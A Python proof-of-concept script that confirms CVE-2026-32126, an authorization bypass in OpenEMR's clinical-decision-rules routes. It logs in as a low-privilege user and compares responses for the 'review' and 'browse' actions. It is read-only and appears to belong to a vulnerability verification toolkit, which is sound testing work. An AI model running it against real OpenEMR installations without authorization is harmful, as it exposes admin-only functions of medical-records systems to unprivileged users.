#!/usr/bin/env python3
"""
CVE-2026-32126 - OpenEMR < 8.0.0.1 CDR authorization bypass (inverted boolean) (read/confirm only)

ControllerRouter::route() enforces the admin/super ACL only when the controller is 'review'
or 'log' (shouldSkipAdminAcl). Every other CDR controller (browse, detail, alerts, ajax,
edit, add) skips the ACL, so any authenticated user can reach admin-only clinical-decision-
rules routes at interface/super/rules/index.php?action=<controller>!<action>.

Tested as the LOW-PRIV user. Confirm (read-only): action=review is correctly DENIED (HTTP
403 / AccessDenied) while action=browse is ALLOWED (HTTP 200) - the differential proves the
inverted-boolean bypass. No GET read action modifies data.

Canonical AMENDER interface: --target --user --password --site --probe-file
Exit: 0 confirmed, 2 not confirmed, 3 env/connection error.
"""
import argparse
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
try:
    from _amender_lib import session_login
    import requests
except ImportError:
    sys.exit(3)

ENDPOINT = "/interface/super/rules/index.php"


def status(sess, base, site, action):
    try:
        r = sess.get(base + ENDPOINT, params={"action": action, "site": site},
                     timeout=20, verify=False)
        return r.status_code, r.text
    except requests.RequestException:
        return None, ""


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--user", default="lowpriv")
    ap.add_argument("--password", default="")
    ap.add_argument("--site", default="default")
    ap.add_argument("--probe-file", dest="probe_file", default="")
    args, _ = ap.parse_known_args()

    base = args.target.rstrip("/")
    sess = session_login(base, args.site, args.user, args.password)
    if sess is None:
        print("[-] Login failed - check credentials/site.")
        return 2

    rev_code, rev_body = status(sess, base, args.site, "review")
    brw_code, brw_body = status(sess, base, args.site, "browse")
    if rev_code is None or brw_code is None:
        print("[-] Request failed.")
        return 2

    denied_review = rev_code == 403 or "access denied" in rev_body.lower() or "invalid acl" in rev_body.lower()
    allowed_browse = brw_code == 200 and "access denied" not in brw_body.lower() and "invalid acl" not in brw_body.lower()

    if denied_review and allowed_browse:
        print("[+] CVE-2026-32126 CONFIRMED - CDR admin ACL bypass (inverted boolean).")
        print("[+] Low-priv '%s': action=review -> %d (denied), action=browse -> %d (allowed, ACL skipped)."
              % (args.user, rev_code, brw_code))
        return 0
    print("[-] Not confirmed: review=%s browse=%s" % (rev_code, brw_code))
    return 2


if __name__ == "__main__":
    sys.exit(main())
